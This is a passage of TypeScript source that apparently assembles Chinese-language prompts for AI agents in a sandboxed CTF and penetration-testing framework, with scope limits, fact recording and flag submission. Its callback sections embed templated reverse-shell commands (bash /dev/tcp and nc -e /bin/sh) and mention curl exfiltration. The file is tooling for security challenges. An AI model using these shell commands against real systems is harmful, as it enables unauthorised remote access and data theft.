import type {
  AgentTranscriptMessage,
  Fact,
  Goal,
  Possibility,
  PossibilitySearchMode,
} from "../types.ts";
import type { AssembledContext } from "../context/context.ts";
import type { ProgressEntry } from "./progress-log.ts";
import {
  formatAssetComponent,
  hasIdentifiedBackendAssetMeta,
  normalizeAssetBanner,
  normalizeAssetComponents,
  summarizeAssetEnrichmentMeta,
} from "../graph/asset-meta.ts";
import { isBinaryCategory } from "../orchestrator/category.ts";
import type { RecommendedSkillHint } from "../orchestrator/skill-loader.ts";
import { extractTaskContainerScope } from "./network-scope.ts";

export { loadAgentToolReference } from "./tool-reference.ts";

/**
 * Prompt construction (spec §5.1).
 *
 * A Subagent receives three parts: scope, delta, directive. The directive
 * states what the agent is chasing; the scope and delta tell it what it
 * already knows. It never receives the whole graph.
 */

export interface PromptAsset {
  id: string;
  name: string;
  kind: string;
  state: string;
  meta?: Record<string, unknown>;
}

export interface PromptBackgroundProcess {
  id: string;
  kind?: "startup" | "agent";
  status?: "running" | "completed" | "failed" | "stopped" | "interrupted";
  label?: string;
  command: string;
  pid: number | null;
  logPath: string;
  outputPath?: string;
  resultSummary?: string;
  exitCode?: number | null;
  durationMs?: number;
  /**
   * Set when the process that owned this job ended while it was still running.
   *
   * This is the only signal that distinguishes "finished" from "was killed
   * mid-flight", and it is what tells a resumed agent the job still needs to be
   * picked up rather than assumed done.
   */
  interrupted?: boolean;
  /** Progress line the script printed before it died, when one can be recovered. */
  lastProgress?: string;
}

/**
 * Render active and recently completed Task-scoped background tasks (`startup`
 * scans and `agent` fuzz/scan/relay jobs) for Subagent or Planner prompts.
 */
export function renderBackgroundTasksSection(
  processes: readonly PromptBackgroundProcess[],
  header = "## 当前任务已存活后台进程（或异步任务，跨 Agent 持久运行；可用 `background_process` 查看/读取）",
): string {
  const lines = processes.map((proc) => {
    const kindTag = proc.kind ? `${proc.kind}, ` : "";
    const statusTag = proc.status ?? "running";
    const durTag =
      typeof proc.durationMs === "number" && proc.durationMs >= 0
        ? `, ${(proc.durationMs / 1000).toFixed(0)}s`
        : "";
    const exitTag =
      proc.status && proc.status !== "running" && proc.exitCode !== null && proc.exitCode !== undefined
        ? `, exit=${proc.exitCode}`
        : "";
    const meta = `pid=${proc.pid ?? "n/a"} | ${kindTag}${statusTag}${exitTag}${durTag}`;
    const outPart = proc.outputPath ? ` | out: \`${proc.outputPath}\`` : "";
    const sumPart = proc.resultSummary ? ` | summary: ${proc.resultSummary}` : "";
    const base = `- [${proc.id}]${proc.label ? ` (${proc.label})` : ""} ${meta} | cmd: \`${proc.command}\` | log: \`${proc.logPath}\`${outPart}${sumPart}`;
    if (!proc.interrupted) return base;
    const progressNote = proc.lastProgress
      ? `从日志末尾读到的最后进度：\`${proc.lastProgress}\``
      : "日志中未找到结构化进度行，先从日志尾部与 artifact/输出文件自行判定完成到哪一步";
    return `${base}\n  ⚠ 未完成（所属进程已中断，不是正常结束）：${progressNote}。先核对日志尾部与输出产物确认实际进度，再从断点续跑，不要从头重跑也不要当成已完成。`;
  });
  return [header, ...lines].join("\n");
}

export interface AcceptedFlagRecord {
  flag: string;
  slot: number | null;
  source: string | null;
}

export interface ValidationProgressSummary {
  acceptedFlags: string[];
  acceptedRecords: AcceptedFlagRecord[];
  rejectedFlags: string[];
  notes: string[];
}

const FLAG_TOKEN_RE = /flag\{[^}]+\}/gi;
const ACCEPTED_FACT_RE = /(平台接受|平台已接收|部分成果已提交|已满足)/;
const REJECTED_FACT_RE = /(平台拒绝|未满足|flag 错误)/;
const FLAG_SLOT_RE = /(?:第\s*(\d+)\s*个\s*flag|flag\s*#\s*(\d+))/i;
const FLAG_SOURCE_RE = /（来源[:：]\s*([^）]+)）/;

/** Format one accepted flag record with its optional stage slot and source location. */
export function renderAcceptedFlagRecord(record: AcceptedFlagRecord): string {
  const slot = record.slot !== null ? `#${record.slot} ` : "";
  const source = record.source ? `（来源: ${record.source}）` : "";
  return `${slot}\`${record.flag}\`${source}`;
}

/** Collect accepted/rejected flag verdicts from recorded `validation/*` Facts. */
export function summarizeValidationProgress(facts: readonly Fact[]): ValidationProgressSummary {
  const acceptedFlags = new Set<string>();
  const recordByFlag = new Map<string, AcceptedFlagRecord>();
  const rejectedFlags = new Set<string>();
  const notes = new Set<string>();

  for (const fact of facts) {
    if (!fact.path.startsWith("validation/")) continue;
    const isRejected = REJECTED_FACT_RE.test(fact.content);
    const isAccepted =
      ACCEPTED_FACT_RE.test(fact.content) &&
      !fact.content.includes("未满足") &&
      !fact.content.includes("平台拒绝");
    const tokens = fact.content.match(FLAG_TOKEN_RE) ?? [];
    if (isAccepted) {
      const slotMatch = FLAG_SLOT_RE.exec(fact.content);
      const rawSlot = slotMatch?.[1] ?? slotMatch?.[2];
      const parsedSlot = rawSlot ? Number(rawSlot) : null;
      const slot =
        parsedSlot !== null && Number.isInteger(parsedSlot) && parsedSlot > 0 ? parsedSlot : null;
      const sourceMatch = FLAG_SOURCE_RE.exec(fact.content);
      const source = sourceMatch?.[1]?.trim() || null;

      for (const token of tokens) {
        acceptedFlags.add(token);
        const existing = recordByFlag.get(token);
        if (!existing) {
          recordByFlag.set(token, { flag: token, slot, source });
        } else {
          if (existing.slot === null && slot !== null) existing.slot = slot;
          if (!existing.source && source) existing.source = source;
        }
      }
      notes.add(fact.content);
    } else if (isRejected) {
      for (const token of tokens) rejectedFlags.add(token);
      notes.add(fact.content);
    }
  }

  return {
    acceptedFlags: Array.from(acceptedFlags),
    acceptedRecords: Array.from(recordByFlag.values()),
    rejectedFlags: Array.from(rejectedFlags),
    notes: Array.from(notes),
  };
}

export interface DiscoverySystemPromptInput {
  taskId: string;
  containerEntrypoints?: string[];
  sharedArtifactsDir?: string;
  /** Concise single-file tool reference injected verbatim into the system prompt. */
  toolReference?: string;
  /** Optional routing table when an operator explicitly configures `toolsDir`. */
  toolReferenceIndex?: string;
  webAccessEnabled?: boolean;
  intelHints?: string[];
}

/**
 * Build durable system-level guardrails injected via Pi's `appendSystemPrompt`
 * so long multi-turn exploration and context compaction do not drop core rules.
 */
export function buildDiscoverySystemPrompt(input: DiscoverySystemPromptInput): string {
  const lines: string[] = [
    "## Suisei 探索规范与边界",
    // Put static cross-task guidelines, intel hints, and tool reference BEFORE
    // per-task identifiers (`taskId`, `containerEntrypoints`, `sharedArtifactsDir`)
    // so every Task and Subagent shares the static system prefix in KV cache.
    "- 严禁读写或执行框架自身源码、配置及数据库。",
    "- 围绕当前分支开展探索，不越权发散无关高耗时试错；脚本保持有限并发、显式超时与精简输出，报错或超时须先排查原因再下结论。",
    "- 遇到专项攻击面或受限操作原语（如无目录枚举时的盲探或批量测试）时，必须按两步履行约定：(1) 先用 `read` 读取 `<available_skills>` 中匹配的 `SKILL.md` 定位当前 primitive 对应的章节；(2) 若该章节指向 `references/<x>.md` 或 `scripts/<y>`，**必须继续 `read`／执行该 reference 或脚本**，再动手写自己的脚本。`SKILL.md` 只是索引，`references/` 才是完整命令、参数与判据 —— 只读了 `SKILL.md` 不等于履行了约定。严禁仅凭几十个手工猜测用例即下 `negative/*` 结论。",
    "- 仅对长期耗时任务（如大词表 Fuzz/爆破、全量模板扫描、耗时编译或长驻中继/监听）使用 `background_process(action=\"start\", ...)` 挂起（相当于 `nohup` 跨 Agent 运行，计入任务成本）以免阻塞当前 Agent；挂起后勿死等，继续其他检查或结束交由后续 Agent 读取日志与产物；快速命令直接用 `bash`，高负载试错避免拖垮跳板与共享节点。",
    "- **长耗时脚本必须可断点续跑且必须打印进度**：任何预期超过单轮预算、或支持断点恢复的脚本（喷洒、目录/参数爆破、批量探针、扫描器封装），一律 (1) 接受 `--offset` / `--resume` 等续跑参数并把已处理游标落盘（如 `artifacts/<name>.progress`），(2) **在正常结束、捕获到 SIGTERM/SIGINT、以及每隔固定批次时都向 stdout 打印一行结构化进度**（形如 `[progress] processed=10234/27644 next_offset=10234 hits=1`）。停止任务时框架先发 SIGTERM 并等待最多 10s 让你输出进度，超时才 SIGKILL；不打印进度的脚本被杀后无人知道跑到哪，只能从头重跑，等于白烧预算。",
    "- 未经实测证实服务端真正拦截前，严禁在本地预过滤候选输入；外层网关/限流拦截（`blocked/edge`、`infra/rate-limit`）须与目标本体否定结论（`negative/*`）严格区分。",
    "- 目标行为突变或失联时优先核查实例变更与漂移，勿反复消耗基础设施/网关节点。",
    `- 仅将经输出明确证实的新结论通过 \`record_fact\` 逐条落库（含准确组件/版本指纹，禁写猜测或重复前情）；大文件先检索定位再局部读取，大输出存 \`artifacts/\`。`,
    `- 图谱与路径结构：围绕独立功能/接口/点位按 \`surface/<功能或接口>/<假设或Sink>\` 组织路径（如接口侧面测绘 \`surface/<接口>\`、具体假设/点位 \`surface/<接口>/<假设>\`、确认利用 \`vuln/*\` / \`exploit/*\`），新 Fact 通过 \`basedOn\` 指向其直接前置事实，形成清晰的分层路径树。`,
    `- 静态真值（如 \`cred/*\` 硬凭据、源码泄露、接口路径与漏洞原理）保持默认静态记录；仅容器重启即失效的运行态前置（已登录 Cookie/Session/JWT、临时注册账号、运行期写入状态）传 \`dynamic: true\`，并将易失 Cookie/Token 原文存入共享 \`artifacts/\` 后在 Fact 写明文件路径与刷新方式（禁硬编码长 Token 原文）。`,
    `- 关键突破标注：仅当获得经实测输出确认的决定性突破（如高权限会话、命令执行或任意读写原语、关键内部凭据/跳板、直接锁定 Goal 的通路）时传入 \`milestone: true\`；纯信息收集（\`recon/*\`）、未取得实证读写/执行/认证能力前的接口/端点指纹（\`surface/*\`）、普通自注册低权限账号、理论描述或常规枚举严禁标为 \`milestone: true\`。`,
    "- 验证失败或前置条件冲突的方向最多尝试有限次适配即记录 `negative/*` 并止损，避免破坏有状态服务。",
    "- **服务与状态隔离红线**：除非当前任务唯一目标即是操作主服务或已无只读/隔离旁路方案，禁止通过停止、重启或覆写关键默认配置来破坏正在承载唯一通信/控制入口的主服务实例；优先采用只读读取、临时/独立上下文或可回滚验证，高并发期间尤其避免对唯一入口做破坏性全局状态变更。",
    "- **前置条件缺失时，派出「补齐前置」的方向而不是停放或收工**：当某条已确证的 Sink/入口因缺少外部实体条件而无法推进时，必须**同时声明一条 `cred/<目标>` 或 `prereq/<目标>` 方向去主动获取该前置**，而不是只把原 Sink 标 `preconditions_met: false` 停放，更不得直接写 `negative/*` 收工。判断标准：只要该前置在本任务内存在**可达成的获取路径**，就必须派人取；仅当该前置在本任务条件下根本不可获得时才可停。拿到前置后原 Sink 立即复起——`negative/*` 只描述「在该前置下不可行」，不得推论整条链不可行。",
    "- 先验条件与正负对照即时止损：执行任何漏洞验证或批量探针前，必须先核实（1）必备前置物件已实际存在（如签名密钥测试须已取得真实 Cookie/Token 样本，鉴权内接口须已取得有效会话），且（2）正负对照基线（Oracle）能明确区分有效与无效响应；若缺少前置样本、入口恒定报错（如全方法 500）致对照失效、或小样本初探零差异命中，立即停止并调用 `record_fact` 写入 `negative/<原路径>`（注明缺失的前置或失效基线），严禁升级为成千上万次无 Oracle 在线字典盲猜；**注意「无 Oracle」不等于「无机会」**：若前置缺失的原因就是「拿不到样本」，正确动作是先取样本（见上条）而非盲猜其结构；通用框架指纹仅作栈上下文参考，不无征兆盲打框架套路。",
    "- 区分本地沙盒与远端靶机：`bash` / `write` 均运行在隔离本地沙盒（非目标靶机本身），切勿将沙盒本地文件/进程误判为靶机状态；沙盒默认私网网卡（如 `172.17.x.x`）处于 NAT 后，目标通常无法直接回连——若下发了「可达回调端点」或 `$SUISEI_CALLBACK_HOST`/`$SUISEI_CALLBACK_PORT` 则监听 `0.0.0.0:<分配端口>` 并使用该地址接收回调，无该端点且确认目标不出网时勿盲目下载隧道工具；同任务并发 Subagent 共享沙盒网络，起临时本地服务优先用分配端口或随机空闲高端口并及时清理，勿强占同一固定端口。",
  ];

  // The tool routing table goes BEFORE the intel hints: hints come from plugin
  // state and can differ between Tasks, so anything after them falls out of the
  // shared KV-cache prefix. The routing table is task-independent and must
  // stay cached for every Task and Subagent.
  if (input.toolReferenceIndex?.trim()) {
    lines.push("", input.toolReferenceIndex.trim());
  } else if (input.toolReference?.trim()) {
    lines.push("", "## 可用环境与工具参考", "", "```text", input.toolReference.trim(), "```");
  }

  for (const hint of input.intelHints ?? []) {
    if (hint.trim()) {
      lines.push(hint.trim());
    }
  }

  if (input.webAccessEnabled) {
    lines.push(
      "- **公网情报检索**：现有知识库未命中或缺少规范/报错细节时，可用 `web_search` / `fetch_content` 按「组件名 + 版本号 + 特征」检索公开技术资料。",
      "- **严禁检索本题题解、writeup 或与本题无关的 flag**：所有结论与凭据须来自本地实测。",
    );
  }

  lines.push("", `## 当前任务上下文`, `- Task: \`${input.taskId}\``);

  if (input.containerEntrypoints && input.containerEntrypoints.length > 0) {
    lines.push(
      `- **严格目标网络边界**：当前入口 ${input.containerEntrypoints.join(", ")}；仅允许攻击上述精确入口，严禁从攻击机侧扫描同网段其他地址（内网须先取得立足点再深入）。`,
    );
  }

  if (input.sharedArtifactsDir) {
    lines.push(
      `- **工作区隔离**：大输出存至 \`${input.sharedArtifactsDir}/\`（以 agent 前缀命名防覆盖）。`,
    );
  }

  return lines.join("\n");
}

export interface PromptInput {
  possibility: Possibility;
  /**
   * The Task's id.
   *
   * The agent needs it to derive the id of the facts it is about to report —
   * a fact id is `sha256(task_id + "\0" + content)`, so with the task id it
   * can compute the id before the fact is written and cite its own new
   * findings as the source of a new direction.
   */
  taskId: string;
  context: AssembledContext;
  goals: Goal[];
  assets: PromptAsset[];
  /**
   * How this agent can reach its Goals' checkers, and any platform commands
   * it may use to obtain its target.
   *
   * The agent may not seal a Goal itself — but it must be able to reach the
   * evidence a checker will judge.
   */
  checkerHints?: string;
  /** Path prefix used to group the facts this agent produces. */
  defaultPath?: string;
  /** Progress log location, so the agent can append to it. */
  progressLogPath?: string;
  /** Workspace directory. */
  workspace: string;
  /**
   * The challenge category, when known (`web` / `binary` / `pentest` / `misc`;
   * legacy `reverse`/`pwn` aliases also route to the unified binary playbook).
   *
   * Selects the playbook below. The default prompt is a web-pentest prompt;
   * giving it to a binary challenge sends the agent at an HTTP endpoint that
   * does not exist.
   */
  category?: string;
  /**
   * Stage-advancement discipline plus the not-yet-tried attack surfaces,
   * pre-rendered by the caller.
   *
   * Passed as text rather than computed here so the prompt module does not
   * depend on the orchestrator's coverage view — the dependency would be
   * circular, and the discipline is caller policy, not prompt vocabulary.
   */
  coverageDiscipline?: string;
  /**
   * Remaining wall-clock budget for this one Subagent, pre-rendered by the
   * caller. Without it an agent keeps enumerating until the hard timeout,
   * and the salvage path — not the agent — decides what the round produced.
   */
  budgetHint?: string;
  /** Shared task artifacts directory across Subagent runs. */
  sharedArtifactsDir?: string;
  /** External challenge identifier if bound to a benchmark/CTF platform. */
  externalId?: string | null;
  /** External container entrypoints allocated to this Task (triggers strict subnet boundary rules). */
  containerEntrypoints?: string[];
  /** Current container restart epoch (> 1 means previous dynamic state was invalidated). */
  containerEpoch?: number;
  /** Model multimodal vision capability (`false` disables `read` on image files). */
  supportsImages?: boolean;
  /** Whether the dedicated single-turn `inspect_image` vision tool is mounted. */
  hasInspectImageTool?: boolean;
  /** Existing validation facts (e.g., partial flags accepted so far) for deduplicating submissions. */
  validationFacts?: Fact[];
  /** Prompt summaries of active vulnerability-intel plugins (e.g. Vollection) for prioritization. */
  intelHints?: string[];
  /** Currently running task-scoped background processes (tunnels, relays, listeners) reusable across subagents. */
  activeBackgroundProcesses?: PromptBackgroundProcess[];
  /** Exploration mode ("bfs" shallow multi-hypothesis sweep vs "dfs" deep verification/exploitation). */
  searchMode?: PossibilitySearchMode;
  /** Host-reachable callback endpoint published from the task's Docker sandbox, if available. */
  callbackEndpoint?: { host: string; port: number; altPort: number };
  /** Direct target-routable callback IP (e.g. container `tun0` IP or `SUISEI_CALLBACK_HOST`) when sharing control netns. */
  callbackHost?: string;
  /** Ordered fallback callback IPs to rotate through when the primary one is unreachable from the target. */
  callbackCandidates?: string[];
  /** Skills matched to this specific branch; require calling `read` on `SKILL.md` before ad-hoc scripting. */
  recommendedSkills?: RecommendedSkillHint[];
  /** Concurrent running/queued sibling Possibilities in the same Task so Subagents avoid duplicate work or declaring overlapping branches. */
  siblingPossibilities?: Array<{
    id: string;
    path: string;
    targetLabel?: string;
    status: "running" | "queued";
  }>;
}

/**
 * The opening directive: role + the part of the workflow that actually
 * differs between challenge types.
 *
 * Every category shares the same discipline (recon → hypothesize → verify →
 * record), so only the *first move* is specialized. The web default is kept
 * verbatim for backwards compatibility with the existing prompt contract.
 */
function renderRoleAndPlaybook(category?: string): string[] {
  if (isBinaryCategory(category)) {
    return [
      "你是二进制与程序分析 Agent，在隔离工作目录分析目标样本或交互服务：先确认格式、架构与保护机制，再定位核心校验/逻辑进行建模与漏洞验证，提取受保护目标或结果。",
    ];
  }
  switch (category?.trim().toLowerCase()) {
    case "pentest":
      return [
        "你是多阶段安全探索 Agent（入口→立足点→权限/横向扩展→目标）。每阶段新获凭据、地址与结果须记为 Fact 供后续复用；多目标任务每取得一项立刻提交，继续推进其余未满足目标。",
      ];
    default:
      return ["你是渗透测试探索 Agent，在隔离工作目录开展探索。"];
  }
}

export function buildDiscoveryPrompt(input: PromptInput): string {
  const parts: string[] = [];
  const taskContainerScope = extractTaskContainerScope(
    { id: input.taskId, externalId: input.externalId ?? null },
    input.assets,
  );
  const entrypoints =
    input.containerEntrypoints && input.containerEntrypoints.length > 0
      ? input.containerEntrypoints
      : taskContainerScope.activeEntrypoints;

  // Order sections from static -> task-shared -> per-agent volatile so sibling
  // Subagents in the same Task/round maximize shared KV prompt cache prefix hits.
  parts.push(renderRoleAndPlaybook(input.category).join("\n"));

  parts.push(
    [
      "## 工具汇报规范",
      "- `record_fact`：**一条一条**实时落库已证实结论（禁写猜测；负结论须说明已测范围、条件与结果；显式指定 `path`；大输出存 `artifacts/`）。",
      "- `asset_update`：发现新服务产品、版本、页面标题或新组件/依赖（真实服务组件与页面标题，如 `components: [{ name: \"fastjson\", version: \"1.2.47\" }]`）时立即调用，系统会自动检索匹配漏洞并把可用 PoC 解压到 `artifacts/vollection/`，向全部运行中 Subagent 广播并返回完整资产与 CVE 情报。",
      "- `vollection`：平台未自动覆盖时再主动查库——源码审计锁定可疑插件/库、平台 Hint 或源码给出 CVE 编号、或需要缩窄关键词时，用 `search`（核心短产品词 + 版本）→ `detail` 核对影响版本 → 按需 `extract_poc`；系统仅自动查询已确认的应用/插件，通用 Web 框架、运行时、代理与占位版本（`0.1.0`、`9.5 (Alpha)`）不会自动查库，也勿对其投入试错。",
      "- **必须探索并结题 (mark done)**：结束前须通过 `record_fact` 记录有效发现或限定范围的负结论，使当前 possibility 明确结题。",
      ...(input.goals.length > 0
        ? [
            "- `submit_result`：拿到具体结果即提交给 checker 复测（工具本身不写入图；通过或部分通过的结果会由主 Agent 自动写为 `validation/*` 并广播全员）。**建议先 `record_fact` 记技术发现再 `submit_result`；平台验收后勿再用 `record_fact` 重复写同一 flag 值**（仅在有新边界如「容器无其他 flag」时补充新发现），部分通过时继续推进其余目标。",
          ]
        : []),
    ].join("\n"),
  );

  parts.push(renderDiscoverySubmissionRules(input.taskId));

  if (input.budgetHint && input.budgetHint.trim().length > 0) {
    parts.push(["## 时间预算", input.budgetHint.trim()].join("\n"));
  }

  if (entrypoints.length > 0) {
    parts.push(
      [
        "## 目标网络边界",
        `- 外部直连仅限: ${entrypoints.join(", ")}；**严禁从攻击侧扫描同网段相邻 IP**（兄弟容器），内网须经已控容器探测。`,
      ].join("\n"),
    );
  }

  if (input.supportsImages === false && input.hasInspectImageTool) {
    parts.push(
      [
        "## 模型视觉能力",
        "- 主模型**不支持图片视觉输入**，请勿用 `read` 读取图片；已挂载 `inspect_image` 工具（调用独立视觉模型并返回简洁文本）。",
      ].join("\n"),
    );
  } else if (input.supportsImages === false) {
    parts.push(
      [
        "## 模型视觉能力",
        "- 当前模型**不支持图片视觉输入**，请勿用 `read` 读取图片文件。",
      ].join("\n"),
    );
  } else if (input.supportsImages === true) {
    parts.push(
      [
        "## 模型视觉能力",
        input.hasInspectImageTool
          ? "- 当前模型**支持视觉识别**，同时挂载了 `inspect_image` 工具，可用 `inspect_image` 或 `read` 查看图片。"
          : "- 当前模型**支持视觉识别**，可通过 `read` 查看图片细节。",
      ].join("\n"),
    );
  }

  if (input.goals.length > 0) {
    const validationSummary = summarizeValidationProgress([
      ...(input.validationFacts ?? []),
      ...input.context.scope,
      ...input.context.delta,
    ]);
    parts.push(
      [
        "## 目标 (Goal)",
        ...input.goals.map(
          (goal) =>
            `- [${goal.id}] ${goal.description}${goal.criteria ? `（判定标准: ${goal.criteria}）` : ""}`,
        ),
        ...(validationSummary.acceptedRecords.length > 0
          ? [
              `- 已通过平台验收的 flag（勿重复提交；**禁止再去以下已验收位置找新 flag，同源位置再生新 UUID 仍对应同一关卡**）: ${validationSummary.acceptedRecords.map(renderAcceptedFlagRecord).join("；")}`,
            ]
          : []),
        ...(validationSummary.rejectedFlags.length > 0
          ? [`- 已被拒绝的无效 flag（勿再提交）: ${validationSummary.rejectedFlags.join(", ")}`]
          : []),
        "- 你可提交 `submit_result` 判定，但**无权宣布达成**（工具本身**不写入图**，由主 Agent 写为 `validation/*` 并在全员达成时封口；收到部分验收提示后勿再用 `record_fact` 重复写同一 flag 值）。",
        ...(input.checkerHints ? [`checker 说明:\n${input.checkerHints}`] : []),
      ].join("\n"),
    );
  }

  const activeIntelHints = (input.intelHints ?? []).map((h) => h.trim()).filter(Boolean);
  const canUseWebVulnIntel = !isBinaryCategory(input.category);
  if (input.assets.length > 0) {
    const assetLines = ["## 资产 (Asset)", ...sortPromptAssets(input.assets).map(renderAsset)];
    if (activeIntelHints.length > 0 && canUseWebVulnIntel) {
      const hasIdentifiedProduct = input.assets.some((a) =>
        hasIdentifiedBackendAssetMeta(a.meta),
      );
      assetLines.push(
        hasIdentifiedProduct
          ? "**[已知组件漏洞优先排查]** 已有指纹，优先检索本地漏洞库与公开技术资料；**禁止检索本题题解、writeup 或无关 flag，不得提交外部无关 flag**。"
          : "**[漏洞知识库提示]** 识别出组件与版本后优先检索本地漏洞库与公开技术资料；**禁止检索本题题解、writeup 或无关 flag，不得提交外部无关 flag**。",
      );
    }
    parts.push(assetLines.join("\n"));
  } else if (activeIntelHints.length > 0 && canUseWebVulnIntel) {
    parts.push(["## 已知漏洞库优先原则", ...activeIntelHints].join("\n"));
  }

  if (input.callbackEndpoint) {
    const ep = input.callbackEndpoint;
    parts.push(
      [
        "## 沙盒可达回调端点",
        `- 已为本任务预发布宿主机侧端口转发：**对外回调地址 \`http://${ep.host}:${ep.port}\`（备用 \`http://${ep.host}:${ep.altPort}\`）**。`,
        `- 在沙盒内监听 \`0.0.0.0:${ep.port}\`（或 \`${ep.altPort}\` / 环境变量 \`$SUISEI_CALLBACK_PORT\`）即可接收目标侧发往 \`${ep.host}:${ep.port}\` 的回连流量；严禁将沙盒内网 \`172.17.x.x\` 作为回调目标。`,
        `- 该通道同样用于反向 shell / 反弹连接：目标侧执行 \`bash -i >& /dev/tcp/${ep.host}/${ep.port} 0>&1\`（或 \`nc ${ep.host} ${ep.port} -e /bin/sh\`）即可回到此处监听端。`,
        "- **监听器一律用 \`background_process\` 启动，不要用 \`bash\` 跑 \`nc -lvnp <port>\` 这类阻塞命令**：\`bash\` 是同步调用，监听不退出就会一直阻塞到超时，超时后进程被回收，目标回连时已无监听。启动后用 \`background_process\` 的 logs/status 查看是否收到连接。",
        "- 同类阻塞型操作（隧道/中继、长连 `socat`、交互式会话等待）同样走 \`background_process\`；短命令（\`curl\` 外带、写文件、单次探测）仍用 \`bash\`。",
      ].join("\n"),
    );
  } else if (input.callbackHost) {
    const candidates = (input.callbackCandidates ?? []).filter((h) => h !== input.callbackHost);
    parts.push(
      [
        "## 沙盒可达回调端点",
        `- 沙盒可经隧道/直连路由接收靶机回连：**对外回调 IP 为 \`${input.callbackHost}\`（环境变量 \`$SUISEI_CALLBACK_HOST\`）**。`,
        `- 需接收模型端点/SSRF/外带回调时，请在沙盒内监听 \`0.0.0.0:<随机空闲高端口>\`（同任务并发 Subagent 共享网络命名空间，严禁强占同一固定端口，严禁使用私网网桥 IP \`172.17.x.x\` / \`172.24.x.x\`），并将 \`http://${input.callbackHost}:<port>\` 提交给目标。`,
        `- 该通道同样用于反向 shell / 反弹连接：目标侧执行 \`bash -i >& /dev/tcp/${input.callbackHost}/<port> 0>&1\`（或 \`nc ${input.callbackHost} <port> -e /bin/sh\`）即可回到此处监听端。`,
        ...(candidates.length > 0
          ? [
              `- **回调 IP 轮换策略**：若目标对 \`${input.callbackHost}\` 的回连始终无连接（监听端零连接、错误回显 \`connect timed out\` / \`No route to host\`），不要反复重试同一地址，改用下一个候选：${candidates.map((h) => `\`${h}\``).join(" → ")}。每换一个地址前先确认监听端仍在 \`background_process\` 存活；\`Connection refused\` 表示地址可达但端口无人监听（换端口而非换 IP），\`connect timed out\` 才是该地址不可路由（换 IP）。全部候选都 \`timed out\` 后再记录 \`negative/*\` 回连不可达。`,
            ]
          : []),
        "- **监听器一律用 \`background_process\` 启动，不要用 \`bash\` 跑 \`nc -lvnp <port>\` 这类阻塞命令**：\`bash\` 是同步调用，监听不退出就会一直阻塞到超时，超时后进程被回收，目标回连时已无监听。启动后用 \`background_process\` 的 logs/status 查看是否收到连接。",
        "- 同类阻塞型操作（隧道/中继、长连 `socat`、交互式会话等待）同样走 \`background_process\`；短命令（\`curl\` 外带、写文件、单次探测）仍用 \`bash\`。",
      ].join("\n"),
    );
  }

  if ((input.containerEpoch ?? 1) > 1 || taskContainerScope.stoppedEntrypoints.length > 0) {
    parts.push(
      [
        "## 容器实例变更警示",
        `第 ${input.containerEpoch ?? 2} 次容器实例` +
          `${entrypoints.length > 0 ? `（可用入口: ${entrypoints.join(", ")}）` : ""}` +
          `${taskContainerScope.stoppedEntrypoints.length > 0 ? `；旧入口 ${taskContainerScope.stoppedEntrypoints.join(", ")} 已停用` : ""}。` +
          "动态运行状态、临时驻留环境与内部动态地址可能已失效，须在新实例复验；但**镜像固有逻辑与已证伪方向不会因重启变化，严禁重复测试已排除方向**；**已验收关卡同源位置禁止重复读取或提交**，直接推进剩余未解目标。",
      ].join("\n"),
    );
  }

  if (input.context.scope.length > 0) {
    parts.push(["## 已知事实 (作用域)", ...input.context.scope.map(renderFact)].join("\n"));
  }

  if (input.context.delta.length > 0) {
    parts.push(["## 新增事实 (增量)", ...input.context.delta.map(renderFact)].join("\n"));
  }

  const seenManualFactIds = new Set<string>();
  const manualFacts = [...input.context.scope, ...input.context.delta].filter((fact) => {
    if (!fact.path.startsWith("manual/")) return false;
    if (seenManualFactIds.has(fact.id)) return false;
    seenManualFactIds.add(fact.id);
    return true;
  });
  if (manualFacts.length > 0) {
    parts.push(
      [
        "## 人工确认环境边界（权威前置约束，严禁质疑、推翻或重复冲突试错）",
        "以下 `manual/*` 为人工确认的环境约束或边界结论，必须直接遵守（区别于普通探索产出的 `negative/*`，普通 `negative/*` 在前提条件或载荷修复后仍可复测）：",
        ...manualFacts.map(renderFact),
      ].join("\n"),
    );
  }

  const seenNegativeFactIds = new Set<string>();
  const negativeFacts = [...input.context.scope, ...input.context.delta].filter((fact) => {
    if (!fact.path.startsWith("negative/")) return false;
    if (seenNegativeFactIds.has(fact.id)) return false;
    seenNegativeFactIds.add(fact.id);
    return true;
  });
  if (negativeFacts.length > 0) {
    parts.push(
      [
        "## 已排除方向与负结论边界（严禁重复已排除测试）",
        ...negativeFacts.map(renderFact),
      ].join("\n"),
    );
  }

  if (input.activeBackgroundProcesses && input.activeBackgroundProcesses.length > 0) {
    parts.push(renderBackgroundTasksSection(input.activeBackgroundProcesses));
  }

  const seeds = input.context.contextSeeds;
  if (
    seeds &&
    (seeds.products.length > 0 ||
      seeds.envPrefixes.length > 0 ||
      seeds.serviceNames.length > 0 ||
      seeds.usernames.length > 0)
  ) {
    const seedLines = [
      "## 跨分支实体词根 (Context Seeds)",
      ...(seeds.products.length > 0 ? [`- 组件/产品词根: ${seeds.products.join(", ")}`] : []),
      ...(seeds.envPrefixes.length > 0
        ? [`- 环境变量前缀: ${seeds.envPrefixes.join(", ")}`]
        : []),
      ...(seeds.serviceNames.length > 0
        ? [`- 服务/别名词根: ${seeds.serviceNames.join(", ")}`]
        : []),
      ...(seeds.usernames.length > 0 ? [`- 已发现用户名: ${seeds.usernames.join(", ")}`] : []),
    ];
    parts.push(seedLines.join("\n"));
  }

  if (input.searchMode === "bfs") {
    parts.push(
      [
        "## 探索策略 (BFS 广度快筛)",
        "- **小深度、多方向并行快筛**：本轮只对当前新发现的功能/接口做浅层横向测绘，严禁在单一假设上死磕复杂载荷或长链爆破。",
        "- 先梳理该接口上 3~5 个正交风险维度（如认证绕过/弱凭据、输入解析/注入、文件或对象访问、状态/业务逻辑、敏感信息暴露等），**每个方向仅做 1~2 次低成本轻量探针**观察差异（状态码、报错签名、参数回显、权限行为）。",
        "- 每项有价值的征兆、Sink 线索或已排除点位，立即用 `record_fact` 按 `surface/<功能或接口>/<假设或Sink>`（无果用 `negative/surface/<功能或接口>/<假设或Sink>`）分条落库，并用 `basedOn` 指向当前接口事实，供调度器后续并行指派独立的 DFS 深度利用。",
        "- **快速收敛**：横向探明主要方向并记录清晰结论后即可收束总结，不要耗尽时间预算。",
      ].join("\n"),
    );
  } else if (input.searchMode === "dfs") {
    parts.push(
      [
        "## 探索策略 (DFS 深度攻坚)",
        "- **单主线深挖验证与利用**：基于当前高信号事实或已定位的漏洞/Sink，沿单一可行攻击路径完成精细验证、绕过构造、利用链闭环或权限/凭据获取。",
